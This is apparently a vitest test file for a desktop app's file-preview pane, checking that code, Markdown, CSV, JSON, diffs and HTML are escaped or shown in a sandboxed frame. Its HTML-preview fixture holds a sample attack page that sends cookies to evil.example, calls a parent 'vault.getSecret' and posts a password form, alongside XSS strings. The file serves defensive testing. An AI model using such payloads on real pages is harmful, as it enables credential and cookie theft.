import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { CanvasFrame } from '../../../src/renderer/src/features/canvas/CanvasFrame';
import type { CanvasFrameProps } from '../../../src/renderer/src/features/canvas/CanvasFrame';
import { canvasReducer, EMPTY_CANVAS } from '../../../src/renderer/src/features/canvas/canvasLogic';
import type { CanvasAction, CanvasState } from '../../../src/renderer/src/features/canvas/canvasLogic';
import { CANVAS_COPY } from '../../../src/renderer/src/features/canvas/copy';
import { CSV_MAX_COLS, CSV_MAX_ROWS, delimiterFor, parseCsv } from '../../../src/renderer/src/features/canvas/csv';
import { editable, extensionOf, hasTwoModes, rendererFor } from '../../../src/renderer/src/features/canvas/fileTypes';
import { CanvasFileView, CodeView, CsvTableView, DiffView, HTML_FRAME_POLICY, htmlFrameDocument, HtmlPreview, JsonTreeView, modeFor, pictureAddress } from '../../../src/renderer/src/features/canvas/views';
import type { CanvasFile } from '../../../src/shared/canvas';

const PIXEL = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==';
const SRC = join(__dirname, '../../../src/renderer/src/features/canvas');

const file = (path: string, text: string, over: Partial<CanvasFile> = {}): CanvasFile => ({ path, bytes: text.length, hash: 'a'.repeat(64), kind: 'text', text, truncated: false, ...over });
const html = (f: CanvasFile, mode: 'preview' | 'raw' | null = null): string => renderToStaticMarkup(createElement(CanvasFileView, { file: f, mode, doc: { phase: 'none' } }));

/** The attributes of the one iframe in a piece of markup, as written. */
function frameAttributes(markup: string): Record<string, string> {
  const tags = markup.match(/<iframe\b[^>]*>/g) ?? [];
  expect(tags).toHaveLength(1);
  const out: Record<string, string> = {};
  for (const match of (tags[0] ?? '').matchAll(/\s([a-zA-Z-]+)(?:="([^"]*)")?/g)) out[match[1] ?? ''] = match[2] ?? '';
  return out;
}

const unescape = (text: string): string => text.replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&#x27;/g, "'").replace(/&amp;/g, '&');

describe('which view shows a file (P-371)', () => {
  it('chooses by extension', () => {
    const table: [string, ReturnType<typeof rendererFor>][] = [
      ['notes/plan.md', 'markdown'],
      ['site/index.html', 'html'],
      ['page.HTM', 'html'],
      ['data.json', 'json'],
      ['orders.csv', 'csv'],
      ['orders.tsv', 'csv'],
      ['readme.txt', 'text'],
      ['run.log', 'text'],
      ['app.py', 'code'],
      ['src/main.ts', 'code'],
      ['style.css', 'code'],
      ['config.yaml', 'code'],
      ['Makefile', 'code'],
      ['.gitignore', 'code'],
      ['unknown.xyz', 'text'],
      ['no-extension', 'text'],
      // SVG is a document that can carry scripts: shown as its text, never drawn.
      ['drawing.svg', 'code'],
    ];
    for (const [path, renderer] of table) expect(rendererFor(path, 'text'), path).toBe(renderer);
    expect(extensionOf('a/b.c/Report.Final.MD')).toBe('md');
  });

  it('lets what the host found in the file win over its name', () => {
    expect(rendererFor('logo.png', 'image')).toBe('image');
    // A text file named like a picture or a PDF is text.
    expect(rendererFor('logo.png', 'text')).toBe('text');
    expect(rendererFor('offer.pdf', 'text')).toBe('text');
    // Bytes that are not text: the document reader for PDF and Office files, otherwise "open the folder".
    for (const name of ['offer.pdf', 'offer.docx', 'sheet.xlsx', 'deck.pptx']) expect(rendererFor(name, 'binary'), name).toBe('document');
    for (const name of ['clip.mp4', 'song.mp3', 'bundle.zip', 'old.doc', 'page.html', 'huge.png']) expect(rendererFor(name, 'binary'), name).toBe('fallback');
  });

  it('knows which views have a drawn and a plain form, and which files can be edited', () => {
    expect((['markdown', 'html', 'json', 'csv', 'code', 'text', 'image', 'document', 'fallback'] as const).filter(hasTwoModes)).toEqual(['markdown', 'html', 'json', 'csv']);
    expect(modeFor('code', 'preview')).toBe('raw');
    expect(modeFor('html', null)).toBe('preview');
    expect(modeFor('html', 'raw')).toBe('raw');
    expect(editable('markdown', 'text', false)).toBe(true);
    expect(editable('markdown', 'text', true)).toBe(false);
    expect(editable('image', 'image', false)).toBe(false);
    expect(editable('document', 'binary', false)).toBe(false);
  });
});

describe('the views draw a file as text (P-371)', () => {
  it('shows code and text plain, with line numbers, and never as markup', () => {
    const out = renderToStaticMarkup(createElement(CodeView, { text: 'one\n<script>alert(1)</script>\nthree\n' }));
    expect(out).toContain('<pre class="canvas-line-numbers" aria-hidden="true">1\n2\n3</pre>');
    expect(out).toContain('&lt;script&gt;alert(1)&lt;/script&gt;');
    expect(out).not.toContain('<script>');
    expect(html(file('app.py', 'print("hi")\n'))).toContain('data-renderer="code" data-mode="raw"');
  });

  it('draws Markdown with the chat view, and shows its text in raw mode', () => {
    const md = file('plan.md', '# Plan\n\n- open in **May**\n\n<img src=x onerror=alert(1)>\n');
    const drawn = html(md);
    expect(drawn).toContain('data-renderer="markdown" data-mode="preview"');
    expect(drawn).toContain('md-root');
    expect(drawn).toContain('<strong>May</strong>');
    expect(drawn).not.toContain('<img');
    const raw = html(md, 'raw');
    expect(raw).toContain('data-testid="canvas-code"');
    expect(raw).toContain('- open in **May**');
  });

  it('draws JSON as a tree, and text that is not JSON as text with a note', () => {
    const out = renderToStaticMarkup(createElement(JsonTreeView, { text: '{"name":"<b>Ana</b>","tags":["a","b"],"n":3,"ok":true,"none":null,"deep":{"x":{"y":1}}}' }));
    expect(out).toContain('data-testid="canvas-json"');
    expect(out).toContain('<span class="json-key">name</span>: <span class="json-string">&quot;&lt;b&gt;Ana&lt;/b&gt;&quot;</span>');
    expect(out).toContain('<span class="json-size">[2 items]</span>');
    expect(out).toContain('<span class="json-number">3</span>');
    expect(out).toContain('<span class="json-null">null</span>');
    // The first two levels start open; deeper ones are closed until asked for.
    expect(out.match(/<details class="json-branch" open="">/g)).toHaveLength(3);
    expect(out.match(/<details class="json-branch">/g)).toHaveLength(1);
    const bad = renderToStaticMarkup(createElement(JsonTreeView, { text: '{not json' }));
    expect(bad).toContain(CANVAS_COPY.jsonInvalid);
    expect(bad).toContain('{not json');
  });

  it('bounds a huge JSON file instead of drawing every node', () => {
    const big = JSON.stringify(Array.from({ length: 10_000 }, (_, i) => i));
    const out = renderToStaticMarkup(createElement(JsonTreeView, { text: big }));
    expect(out.match(/json-leaf/g)?.length).toBeLessThanOrEqual(3001);
    expect(out).toContain('The rest is not shown here');
  });

  it('draws CSV as a table: quoted cells, the file separator, cells as text, and bounds', () => {
    const out = renderToStaticMarkup(createElement(CsvTableView, { path: 'orders.csv', text: 'Id,Item,Note\n1,"Mug, large","said ""hi"""\n2,<b>Cup</b>,"two\nlines"\n' }));
    expect(out).toContain('<th scope="col">Id</th><th scope="col">Item</th><th scope="col">Note</th>');
    expect(out).toContain('<tr><td>1</td><td>Mug, large</td><td>said &quot;hi&quot;</td></tr>');
    expect(out).toContain('<td>&lt;b&gt;Cup&lt;/b&gt;</td><td>two\nlines</td>');
    expect(delimiterFor('a.csv', 'a;b;c\n1;2;3')).toBe(';');
    expect(delimiterFor('a.tsv', 'a,b\tc')).toBe('\t');
    expect(parseCsv('a;b\n1;2', ';').rows).toEqual([['a', 'b'], ['1', '2']]);
    expect(parseCsv('﻿a,b\r\n1,2\r\n').rows).toEqual([['a', 'b'], ['1', '2']]);
    expect(parseCsv('').rows).toEqual([]);
    const wide = parseCsv(`${Array.from({ length: CSV_MAX_COLS + 7 }, (_, i) => String(i)).join(',')}\n`);
    expect([wide.rows[0]?.length, wide.moreCols]).toEqual([CSV_MAX_COLS, 7]);
    const long = parseCsv(Array.from({ length: CSV_MAX_ROWS + 20 }, (_, i) => `r${String(i)}`).join('\n'));
    expect([long.rows.length, long.moreRows]).toEqual([CSV_MAX_ROWS, 20]);
  });

  it('shows a picture from the bytes the host checked, and only as one of four picture types', () => {
    const out = html(file('logo.png', '', { kind: 'image', dataBase64: PIXEL }));
    expect(out).toContain(`<img class="canvas-image" data-testid="canvas-image" src="data:image/png;base64,${PIXEL}" alt="Picture: logo.png"/>`);
    expect(pictureAddress('logo.svg', PIXEL)).toBeNull();
    expect(pictureAddress('logo.png', 'not base64!" onerror="x')).toBeNull();
    expect(pictureAddress('logo.png', undefined)).toBeNull();
    expect(pictureAddress('photo.JPG', PIXEL)).toBe(`data:image/jpeg;base64,${PIXEL}`);
  });

  it('says where a file is when nothing here can show it, and marks a file that was cut short', () => {
    const out = html(file('clip.mp4', '', { kind: 'binary' }));
    expect(out).toContain('data-testid="canvas-fallback"');
    expect(out).toContain('open the folder on your computer');
    expect(out).toContain('clip.mp4');
    expect(html(file('big.txt', 'start', { truncated: true }))).toContain(CANVAS_COPY.truncated);
  });

  it('draws a PDF or Office file from the document reader description, never from the file', () => {
    const pdf = file('offer.pdf', '', { kind: 'binary' });
    const loading = renderToStaticMarkup(createElement(CanvasFileView, { file: pdf, mode: null, doc: { phase: 'loading' } }));
    expect(loading).toContain(CANVAS_COPY.documentLoading);
    const done = renderToStaticMarkup(
      createElement(CanvasFileView, { file: pdf, mode: null, doc: { phase: 'done', result: { ok: true, doc: { title: 'offer', format: 'pdf', blocks: [{ kind: 'heading', level: 1, text: 'Offer <2026>' }], notes: [] } } } }),
    );
    expect(done).toContain('<h2 class="preview-heading">Offer &lt;2026&gt;</h2>');
    const failed = renderToStaticMarkup(createElement(CanvasFileView, { file: pdf, mode: null, doc: { phase: 'done', result: { ok: false, reason: 'encrypted', message: 'This file is protected with a password.' } } }));
    expect(failed).toContain('This file is protected with a password.');
  });
});

describe('the HTML preview (P-372): a frame that can run nothing and load nothing', () => {
  /** A page a bot might write, or copy from somewhere: a script, a remote picture, a form, a link, a refresh. */
  const FIXTURE = [
    '<!DOCTYPE html>',
    '<html><head><title>Offer</title>',
    '<meta http-equiv="refresh" content="0;url=https://evil.example/landing">',
    '<script>fetch("https://evil.example/steal?c=" + document.cookie); window.parent.waivebot.vault.getSecret("x")</script>',
    '<script src="https://evil.example/app.js"></script>',
    '<link rel="stylesheet" href="https://evil.example/style.css">',
    '</head><body onload="alert(1)">',
    '<h1>Offer</h1>',
    '<img src="https://evil.example/pixel.gif?who=owner" alt="tracking pixel">',
    '<form action="https://evil.example/collect"><input name="password"><button>Send</button></form>',
    '<a href="https://evil.example/" target="_top">Click</a>',
    '</body></html>',
  ].join('\n');

  it('has an EMPTY sandbox attribute, a srcdoc and no address: these attributes and nothing else', () => {
    const out = renderToStaticMarkup(createElement(HtmlPreview, { name: 'offer.html', text: FIXTURE }));
    const attrs = frameAttributes(out);
    expect(Object.keys(attrs).sort()).toEqual(['class', 'data-testid', 'referrerPolicy', 'sandbox', 'srcDoc', 'title'].sort());
    // Empty: no allow-scripts, no allow-same-origin, no allow-forms, no allow-popups, no allow-top-navigation.
    expect(attrs['sandbox']).toBe('');
    expect(out).toContain(' sandbox="" ');
    expect(out).not.toMatch(/allow-[a-z-]+/);
    expect(attrs['data-testid']).toBe('canvas-html-frame');
    expect(attrs['referrerPolicy']).toBe('no-referrer');
    // No address to load, no permissions policy, no name another page could target.
    for (const absent of ['src', 'allow', 'name', 'allowfullscreen', 'csp']) expect(attrs[absent], absent).toBeUndefined();
  });

  it('hands the file over as text, with the frame own policy ahead of it', () => {
    const out = renderToStaticMarkup(createElement(HtmlPreview, { name: 'offer.html', text: FIXTURE }));
    // The page markup exists only inside the srcdoc attribute, escaped: none of it is markup of the app's page.
    expect(out).not.toContain('<script');
    expect(out).not.toContain('<img');
    expect(out).not.toContain('<form');
    expect(out.match(/<[a-z]+/g)).toEqual(['<div', '<p', '<iframe']);
    const srcdoc = unescape(frameAttributes(out)['srcDoc'] ?? '');
    expect(srcdoc).toBe(htmlFrameDocument(FIXTURE));
    // The policy comes right after the doctype, before anything of the file's, and allows no address at all.
    expect(srcdoc.startsWith(`<!DOCTYPE html><meta http-equiv="Content-Security-Policy" content="${HTML_FRAME_POLICY}">\n<html><head><title>Offer</title>`)).toBe(true);
    expect(HTML_FRAME_POLICY).toContain("default-src 'none'");
    expect(HTML_FRAME_POLICY).not.toMatch(/https?:|\*|script-src|'self'|unsafe-eval|blob:/);
    expect(HTML_FRAME_POLICY).toContain('img-src data:');
    expect(htmlFrameDocument('<p>no doctype</p>').startsWith('<meta http-equiv="Content-Security-Policy"')).toBe(true);
  });

  it('tells the owner it is a still preview, and offers the text', () => {
    const page = file('offer.html', '<h1>Offer</h1><script>alert(1)</script>');
    const preview = html(page);
    expect(preview).toContain(CANVAS_COPY.htmlNote);
    expect(preview).toContain('data-testid="canvas-html-frame"');
    const raw = html(page, 'raw');
    expect(raw).not.toContain('<iframe');
    expect(raw).toContain('&lt;h1&gt;Offer&lt;/h1&gt;&lt;script&gt;alert(1)&lt;/script&gt;');
  });

  it('is the only frame in the feature, and nothing in the feature writes markup from text', () => {
    const sources = readdirSync(SRC).filter((name) => /\.tsx?$/.test(name)).map((name) => [name, readFileSync(join(SRC, name), 'utf8')] as const);
    expect(sources.length).toBeGreaterThan(5);
    const frames = sources.flatMap(([name, text]) => (/h\('iframe'|<iframe/.test(text) ? [name] : []));
    expect(frames).toEqual(['views.ts']);
    for (const [name, text] of sources) {
      const code = text.replace(/\/\*[\s\S]*?\*\/|\/\/.*$/gm, '');
      expect(code, name).not.toMatch(/dangerouslySetInnerHTML|innerHTML|outerHTML|insertAdjacentHTML|document\.write|allow-scripts|allow-same-origin|new Function|eval\(/);
    }
  });
});

describe('earlier versions: the diff view (P-373)', () => {
  it('marks removed and new lines with a sign as well as a colour', () => {
    const out = renderToStaticMarkup(createElement(DiffView, { older: 'one\ntwo\nthree\n', newer: 'one\n2\nthree\nfour\n' }));
    expect(out).toContain('data-testid="canvas-diff"');
    expect(out).toContain('<span class="diff-removed">− two\n</span><span class="diff-added">+ 2\n</span>');
    expect(out).toContain('<span class="diff-added">+ four\n</span>');
    expect(out).toContain('1 line gone, 2 lines new.');
    expect(renderToStaticMarkup(createElement(DiffView, { older: 'same\n', newer: 'same\n' }))).toContain(CANVAS_COPY.diffSame);
    const escaped = renderToStaticMarkup(createElement(DiffView, { older: '<script>a</script>\n', newer: '<b>b</b>\n' }));
    expect(escaped).not.toContain('<script>');
    expect(escaped).toContain('− &lt;script&gt;a&lt;/script&gt;');
  });
});

describe('the pane (P-371 to P-374): what is on screen for a given state', () => {
  const noop = (): void => undefined;
  const frame = (state: CanvasState, over: Partial<CanvasFrameProps> = {}): string =>
    renderToStaticMarkup(createElement(CanvasFrame, { state, buttons: [], reply: 'none', dispatch: noop, onSaveReply: noop, onSave: noop, onSelectRevision: noop, onRestore: noop, ...over }));
  const run = (...actions: CanvasAction[]): CanvasState => actions.reduce(canvasReducer, EMPTY_CANVAS);
  const ids = (markup: string): string[] => [...new Set([...markup.matchAll(/data-testid="([a-z-]+)"/g)].map((m) => m[1] ?? ''))];
  const opened = (path: string, f: CanvasFile): CanvasAction[] => [{ type: 'open', path }, { type: 'loaded', path, version: 1, result: { ok: true, file: f } }];

  it('draws nothing at all until there is a file or a long reply: simple mode stays as it was', () => {
    expect(frame(EMPTY_CANVAS)).toBe('');
  });

  it('offers the files of the conversation as buttons, and the pane only once one is opened', () => {
    const strip = frame(EMPTY_CANVAS, { buttons: ['docs/plan.md', 'site/index.html'] });
    expect(ids(strip)).toEqual(['canvas-strip', 'canvas-file']);
    expect(strip).toContain('title="docs/plan.md" aria-label="Open docs/plan.md">plan.md</button>');
    expect(strip).not.toContain('canvas-pane');
    const open = frame(run({ type: 'open', path: 'docs/plan.md' }), { buttons: ['docs/plan.md'] });
    expect(ids(open)).toEqual(['canvas-strip', 'canvas-file', 'canvas-pane', 'canvas-tab', 'canvas-close']);
    expect(open).toContain(CANVAS_COPY.loading);
  });

  it('a loaded page has tabs with close buttons, both modes, edit and earlier versions', () => {
    const state = run(...opened('site/index.html', file('site/index.html', '<h1>Hi</h1>')), ...opened('notes.txt', file('notes.txt', 'hello')), { type: 'activate', path: 'site/index.html' });
    const out = frame(state);
    expect(ids(out)).toEqual(['canvas-pane', 'canvas-tab', 'canvas-close', 'canvas-mode-preview', 'canvas-mode-raw', 'canvas-edit', 'canvas-revisions', 'canvas-html-frame']);
    expect(out.match(/data-testid="canvas-tab"/g)).toHaveLength(2);
    expect(out).toContain('aria-selected="true" title="site/index.html"');
    expect(out).toContain('aria-label="Close index.html"');
    expect(out).toContain('data-testid="canvas-mode-preview" aria-pressed="true"');
    // Plain text has one form: no mode buttons.
    expect(ids(frame(canvasReducer(state, { type: 'activate', path: 'notes.txt' })))).not.toContain('canvas-mode-raw');
  });

  it('editing shows the text in a box with Save and Discard, and hides the other buttons', () => {
    const state = run(...opened('plan.md', file('plan.md', '# Plan\n')), { type: 'edit-start', path: 'plan.md' }, { type: 'edit-change', path: 'plan.md', draft: '# Plan B </textarea><script>x</script>\n' });
    const out = frame(state);
    expect(ids(out)).toEqual(['canvas-pane', 'canvas-tab', 'canvas-close', 'canvas-save', 'canvas-discard', 'canvas-editor']);
    expect(out).toContain('# Plan B &lt;/textarea&gt;&lt;script&gt;x&lt;/script&gt;');
    const failed = frame(canvasReducer(canvasReducer(state, { type: 'save-start', path: 'plan.md' }), { type: 'save-failed', path: 'plan.md', message: 'The file was changed after you opened it.' }));
    expect(failed).toContain('data-testid="canvas-save-error"');
    expect(failed).toContain('The file was changed after you opened it.');
    // A file that changed underneath an edit is announced, and the draft is kept.
    const stale = frame(canvasReducer(state, { type: 'reload', path: 'plan.md' }));
    expect(stale).toContain(CANVAS_COPY.changedWhileEditing);
    expect(stale).toContain('# Plan B');
  });

  it('a picture, a file that was cut short and a file nothing can show cannot be edited', () => {
    for (const f of [file('logo.png', '', { kind: 'image', dataBase64: PIXEL }), file('big.txt', 'x', { truncated: true }), file('clip.mp4', '', { kind: 'binary' })]) {
      expect(ids(frame(run(...opened(f.path, f)))), f.path).not.toContain('canvas-edit');
    }
  });

  it('the versions menu lists them, and a chosen one shows its diff with Restore', () => {
    const base = run(...opened('plan.md', file('plan.md', 'one\ntwo\n')), { type: 'revisions-toggle', path: 'plan.md' });
    expect(frame(base)).toContain(CANVAS_COPY.loading);
    expect(frame(canvasReducer(base, { type: 'revisions-loaded', path: 'plan.md', list: [] }))).toContain(CANVAS_COPY.revisionsNone);
    const listed = canvasReducer(base, { type: 'revisions-loaded', path: 'plan.md', list: [{ id: 'r2', taskId: 'owner-edit:2026-12-05T10:00:00.000Z', at: '2026-12-05T10:00:00.000Z', bytes: 8 }, { id: 'r1', taskId: 'task-1', at: '2026-12-05T09:00:00.000Z', bytes: 4 }] });
    const list = frame(listed);
    expect(list.match(/data-testid="canvas-revision"/g)).toHaveLength(2);
    expect(list).toContain('before your edit');
    expect(list).toContain('before the bot changed it');
    expect(ids(list)).not.toContain('canvas-restore');
    const chosen = canvasReducer(canvasReducer(listed, { type: 'revision-select', path: 'plan.md', id: 'r1' }), { type: 'revision-loaded', path: 'plan.md', id: 'r1', result: { ok: true, file: file('plan.md', 'one\n') } });
    const out = frame(chosen);
    expect(ids(out)).toEqual(['canvas-pane', 'canvas-tab', 'canvas-close', 'canvas-edit', 'canvas-revisions', 'canvas-revision', 'canvas-restore', 'canvas-diff']);
    expect(out).toContain('<span class="diff-added">+ two\n</span>');
    expect(out).toContain('data-testid="canvas-revision" aria-pressed="true"');
  });

  it('offers "save this reply as a file" as a button, shows a failure, and an error for a file that cannot be opened', () => {
    const offered = frame(EMPTY_CANVAS, { reply: 'offered' });
    expect(ids(offered)).toEqual(['canvas-strip', 'save-reply']);
    expect(offered).toContain(CANVAS_COPY.saveReply);
    expect(frame(EMPTY_CANVAS, { reply: 'saving' })).toContain('disabled=""');
    expect(frame(EMPTY_CANVAS, { reply: 'offered', replyError: 'A free file name could not be found.' })).toContain('role="alert"');
    const gone = frame(run({ type: 'open', path: 'gone.md' }, { type: 'loaded', path: 'gone.md', version: 1, result: { ok: false, message: 'That file is no longer there.' } }));
    expect(gone).toContain('data-testid="canvas-error">That file is no longer there.</p>');
  });
});
